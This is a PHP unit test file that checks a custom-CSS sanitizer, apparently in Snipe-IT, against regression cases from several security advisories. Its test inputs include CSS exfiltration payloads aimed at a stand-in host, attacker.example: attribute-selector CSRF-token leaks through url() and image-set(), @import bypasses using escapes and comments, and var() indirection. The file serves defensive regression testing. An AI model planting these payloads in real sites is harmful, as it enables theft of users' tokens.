<?php

namespace Tests\Unit\Models;

use App\Models\Setting;

function withCustomCss(string $css): string
{
    $settings = Setting::getSettings();
    $settings->custom_css = $css;
    $settings->save();

    return $settings->show_custom_css();
}

test('plain css passes through unchanged', function () {
    $out = withCustomCss('.nav > li { color: #ff0000; }');

    expect($out)->toContain('.nav > li');
    expect($out)->toContain('#ff0000');
});

test('double quoted selector survives', function () {
    $out = withCustomCss('input[name="_token"] { display: none; }');

    expect($out)->toContain('name="_token"');
});

test('import at rule is stripped', function () {
    $out = withCustomCss('@import url("https://attacker.example/exfil.css");');

    expect($out)->not->toContain('@import');
    expect($out)->not->toContain('attacker.example');
});

test('import at rule stripped case insensitive', function () {
    $out = withCustomCss('@IMPORT "https://attacker.example/exfil.css";');

    expect($out)->not->toContain('IMPORT');
    expect($out)->not->toContain('attacker.example');
});

test('external url is stripped', function () {
    $out = withCustomCss('body { background: url("https://attacker.example/track.png"); }');

    expect($out)->not->toContain('attacker.example');
});

test('protocol relative url is stripped', function () {
    $out = withCustomCss('body { background: url(//attacker.example/track.png); }');

    expect($out)->not->toContain('attacker.example');
});

test('data uri is stripped', function () {
    $out = withCustomCss('body { background: url(data:image/png;base64,AAAA); }');

    expect($out)->not->toContain('data:');
});

test('relative url is preserved', function () {
    $out = withCustomCss('.brand { background: url("/uploads/logo.png"); }');

    expect($out)->toContain('/uploads/logo.png');
});

test('html tags are stripped', function () {
    $out = withCustomCss('body { color: red; }<script>alert(1)</script>');

    // Inner text ("alert(1)") survives strip_tags but is harmless inside
    // <style>, since the CSS parser skips unrecognized tokens. What
    // matters is that no HTML tag boundary reaches the layout.
    expect($out)->not->toContain('<script');
    expect($out)->not->toContain('</script');
    expect($out)->not->toContain('<');
});

test('attribute selector csrf exfil payload is neutered', function () {
    $payload = 'input[name="_token"][value^="a"] { background: url("https://attacker.example/?t=a"); }';

    $out = withCustomCss($payload);

    expect($out)->not->toContain('attacker.example');
});

test('empty custom css returns empty string', function () {
    $out = withCustomCss('');

    expect($out)->toBe('');
});

// The regex previously required at least one whitespace character
// between @import and the following token. CSS tokenizes @import
// followed by a string, url(), or ident as a valid at-rule with
// no whitespace required, so the bare-quote form below reached
// the browser untouched under the old pattern.
test('import at rule without whitespace is stripped', function () {
    $out = withCustomCss('@import"https://attacker.example/exfil.css";');

    expect($out)->not->toContain('@import');
    expect($out)->not->toContain('attacker.example');
});

// CSS strips comments during tokenization, so @import/*x*/"url"
// is equivalent to @import "url". The previous \s+ pattern didn't
// treat comment tokens as whitespace, so the payload survived.
test('import at rule with comment between is stripped', function () {
    $out = withCustomCss('@import/*comment*/"https://attacker.example/exfil.css";');

    expect($out)->not->toContain('@import');
    expect($out)->not->toContain('attacker.example');
});

// url() values are subject to CSS escape decoding. `\2F` decodes
// to `/`, so `\2F\2F attacker.example` becomes `//attacker.example`
// at browser render time. The scheme regex previously ran against
// the raw pre-decode literal and missed the bypass.
test('backslash hex escaped protocol relative url is stripped', function () {
    $out = withCustomCss('body { background: url("\2F\2F attacker.example/track.png"); }');

    expect($out)->not->toContain('attacker.example');
});

// Second CSS escape shape: `\X` where X is any non-hex char
// produces X literally. `\/\/attacker.example` decodes to
// `//attacker.example`. Same class of bypass, different escape form.
test('backslash char escaped protocol relative url is stripped', function () {
    $out = withCustomCss('body { background: url("\/\/attacker.example/track.png"); }');

    expect($out)->not->toContain('attacker.example');
});

// GHSA-gc22-r333-8q45 regression coverage. The reporter's PoC:
// CSS lets you write hex escapes inside identifiers, so
// `@\69 mport` (where `\69 ` is the hex escape for 0x69 = 'i')
// parses as `@import` in a browser but did not match the
// source-text regex looking for the literal `@import`. The fix
// refuses any CSS containing a backslash outright, matching the
// posture the url() guard was already using for its own escape
// bypass class.
test('import at rule with hex escaped ident is stripped', function () {
    $out = withCustomCss('@\69 mport"https://attacker.example/exfil.css";');

    expect($out)->not->toContain('attacker.example');
    expect($out)->not->toContain('mport');
});

// Full six-digit hex escape variant of the same bypass class.
// `\000069` also decodes to 'i'. Rejecting all backslashes covers
// every hex escape length CSS accepts.
test('import at rule with full hex escaped ident is stripped', function () {
    $out = withCustomCss('@\000069mport"https://attacker.example/exfil.css";');

    expect($out)->not->toContain('attacker.example');
    expect($out)->not->toContain('mport');
});

// CSS strips comments during tokenization at every position except
// inside strings, so `@im/*c*/port` parses as `@import` even though
// no version of the source-text regex could ever match that literal.
// The fix strips comments before running the regex.
test('import at rule with comment inside keyword is stripped', function () {
    $out = withCustomCss('@im/*c*/port "https://attacker.example/exfil.css";');

    expect($out)->not->toContain('attacker.example');
    expect($out)->not->toContain('@import');
});

// Positive control: legitimate CSS with a comment should still
// render (comments are stripped before sanitizing, but the
// surrounding CSS survives).
test('legitimate css with comments is preserved', function () {
    $out = withCustomCss("/* branding header */\nbody { color: #ff0000; }\n/* end */");

    expect($out)->toContain('body');
    expect($out)->toContain('#ff0000');
});

// Positive control: any CSS containing a backslash is rejected
// wholesale, matching the docstring on the new guard. This is a
// trade-off flagged in the fix comment: legitimate CSS with escape
// sequences (rare in branding) is refused, and the operator sees
// an empty output rather than partially-sanitized input.
test('css with stray backslash is rejected', function () {
    $out = withCustomCss('body { content: "hi\\A world"; }');

    expect($out)->toBe('');
});

// GHSA-v279-2q6w-g8j4 regression coverage. The old denylist
// required `//` after the scheme (matching only `http://`,
// `https://`, or `//`). `http:host:port/path` shapes carry a
// scheme with no authority slashes, so they slipped past. A
// browser still resolves this to a cross-origin fetch when the
// page scheme differs from the URL scheme (an https page loading
// `http:evil` becomes a cross-origin GET). Fix converts the check
// to a scheme allowlist that rejects anything starting with a
// URI scheme or `//`.
test('scheme only url without authority slashes is stripped', function () {
    $out = withCustomCss('body { background: url(http:127.0.0.1:9931/bg); }');

    expect($out)->not->toContain('127.0.0.1');
    expect($out)->not->toContain('9931');
});

// Same class, https variant.
test('scheme only https url without authority slashes is stripped', function () {
    $out = withCustomCss('body { background: url(https:attacker.example:443/bg); }');

    expect($out)->not->toContain('attacker.example');
});

// Other schemes the old denylist didn't enumerate. The allowlist
// rejects every scheme uniformly, so `mailto:`, `ftp:`, `file:`,
// and any future custom scheme (`chrome:`, `about:`, etc.) all
// get rejected without needing explicit enumeration.
test('arbitrary scheme urls are stripped', function () {
    foreach (['mailto:test@example.com', 'ftp://example.com/foo', 'file:///etc/passwd', 'chrome://settings'] as $scheme) {
        $out = withCustomCss('body { background: url('.$scheme.'); }');
        $this->assertStringNotContainsString($scheme, $out, "Expected `{$scheme}` to be stripped from url() value.");
    }
});

// Positive control: legitimate same-origin relative URLs continue
// to render. Branding assets uploaded through the settings UI
// land under /uploads/, so the primary legitimate reference shape
// is a root-relative path starting with a single `/`.
test('root relative upload path is preserved', function () {
    $out = withCustomCss('body { background: url(/uploads/logos/branding.png); }');

    expect($out)->toContain('/uploads/logos/branding.png');
});

// Positive control: relative paths (no leading slash) also pass,
// for CSS that references sibling paths relative to its own base
// URL. Same-origin by construction.
test('relative path is preserved', function () {
    $out = withCustomCss('body { background: url(images/logo.png); }');

    expect($out)->toContain('images/logo.png');
});

// Regression for the HusseinTahaSEC report (incomplete fix of
// GHSA-v279-2q6w-g8j4). The url() allowlist tightening missed
// the sibling CSS image-loading primitives image(), image-set(),
// cross-fade(), and the -webkit- variants. All of them reach the
// same external-resource fetch primitive the url() allowlist
// exists to gate, so a superuser could plant
// `input[name="_token"][value^="a"] { background-image: image-set("https://attacker/a"); }`
// and exfiltrate CSRF tokens character-by-character via
// attribute-selector rules. Fix strips every non-url()
// image-loading function call entirely, since legitimate
// custom-branding CSS uses url() for logos.
test('image set function is stripped', function () {
    $out = withCustomCss('body { background-image: image-set("https://attacker.example/a" 1x, "https://attacker.example/b" 2x); }');

    expect($out)->not->toContain('image-set');
    expect($out)->not->toContain('attacker.example');
});

test('image function is stripped', function () {
    $out = withCustomCss('body { background-image: image("https://attacker.example/exfil"); }');

    expect($out)->not->toContain('image(');
    expect($out)->not->toContain('attacker.example');
});

test('webkit image set function is stripped', function () {
    // -webkit-image-set is the vendor-prefixed sibling of image-set
    // and reaches the same fetch primitive. Older Safari / Chrome
    // honor it. Must be stripped alongside the unprefixed form.
    $out = withCustomCss('body { background: -webkit-image-set(url("https://attacker.example/a") 1x); }');

    expect($out)->not->toContain('-webkit-image-set');
    expect($out)->not->toContain('attacker.example');
});

test('cross fade function is stripped', function () {
    // cross-fade can take image() or image-set() as children, so
    // leaving it unstripped would let an attacker nest the real
    // fetch call inside a cross-fade wrapper and bypass stripping
    // of the inner. The outer-function strip handles the whole
    // function call via balanced-paren walking.
    $out = withCustomCss('body { background-image: cross-fade(url("https://attacker.example/a") 50%, url("https://attacker.example/b") 50%); }');

    expect($out)->not->toContain('cross-fade');
    expect($out)->not->toContain('attacker.example');
});

test('attribute selector image set csrf exfil payload is neutered', function () {
    // Reporter's PoC verbatim. Simulated attribute-based token
    // exfil shape, demonstrates image-set() stripped before any
    // url inside gets a chance to run through the allowlist.
    $out = withCustomCss(
        'input[name="_token"][value^="a"] { background-image: image-set("https://attacker.example/c?a"); }'
        .'input[name="_token"][value^="b"] { background-image: image-set("https://attacker.example/c?b"); }'
        .'* { background-image: image("https://attacker.example/ping"); }'
    );

    expect($out)->not->toContain('attacker.example');
    expect($out)->not->toContain('image-set');
    expect($out)->not->toContain('image(');
});

test('var indirection through custom property is blocked', function () {
    /*
     * GHSA-gmvp-6qh3-5xm6: Reporter's PoC. `url()` scheme check sees
     * `var(--b)` which has no scheme literal, but the browser resolves
     * the variable at computed-value time and fetches the stashed URL.
     */
    $out = withCustomCss(':root{--b:"https://attacker.example/p"}body{background:url(var(--b))}');

    expect($out)->not->toContain('attacker.example');
    expect($out)->not->toContain('--b');
    expect($out)->not->toContain('var(');
});

test('custom property declaration alone is blocked', function () {
    /*
     * A planter could override one of Snipe-IT's own :root variables
     * to redirect any builtin rule that reads it, so refuse the
     * declaration shape outright even without a visible url().
     */
    $out = withCustomCss(':root { --primary-color: red; } .nav { color: black; }');

    expect($out)->toBe('');
});

test('reading an existing variable still works', function () {
    /*
     * Admin branding CSS legitimately reads existing Snipe-IT
     * variables (e.g. to recolor nav elements). The fix must not
     * break that use case.
     */
    $out = withCustomCss('.nav > li { color: var(--primary-color); }');

    expect($out)->toContain('var(--primary-color)');
});

test('var inside url argument is rejected defense in depth', function () {
    /*
     * Defense-in-depth check inside the url() callback. Exercise it
     * directly by feeding a CSS payload that uses var() only inside a
     * url() argument (no top-level --* declaration to trip the earlier
     * guard). The url() must emit empty while the surrounding rule
     * still carries through.
     */
    $out = withCustomCss('body { background: url(var(--existing-color)); color: red; }');

    expect($out)->not->toContain('var(');
    expect($out)->toContain('color: red');
});

test('balanced paren walker handles nested url inside image set', function () {
    // image-set can wrap url() calls as children. The stripper
    // must not stop at the inner close-paren of the nested url(),
    // which a naive non-balanced regex would do. Balanced-paren
    // walking in stripImageLoadingFunctions handles this.
    $out = withCustomCss('body { background: image-set(url("https://attacker.example/a") 1x, url("https://attacker.example/b") 2x); color: red; }');

    expect($out)->not->toContain('attacker.example');
    expect($out)->not->toContain('image-set');

    // Non-stripped CSS after the function should still be present
    // and well-formed.
    expect($out)->toContain('color: red');
});

test('control bytes in url argument are rejected', function (string $payload) {
    $out = withCustomCss($payload);

    expect($out)->not->toContain('attacker.example');
})->with([
    'vertical tab before scheme' => ["body { background: url(\"\x0Bhttps://attacker.example/x\"); }"],
    'null byte before scheme' => ["body { background: url(\"\x00https://attacker.example/x\"); }"],
    'SOH before scheme' => ["body { background: url(\"\x01https://attacker.example/x\"); }"],
    'unit separator before scheme' => ["body { background: url(\"\x1Fhttps://attacker.example/x\"); }"],
    'DEL before scheme' => ["body { background: url(\"\x7Fhttps://attacker.example/x\"); }"],
    'control byte inside path' => ["body { background: url(\"https://attacker.example/\x0Bexfil\"); }"],
]);
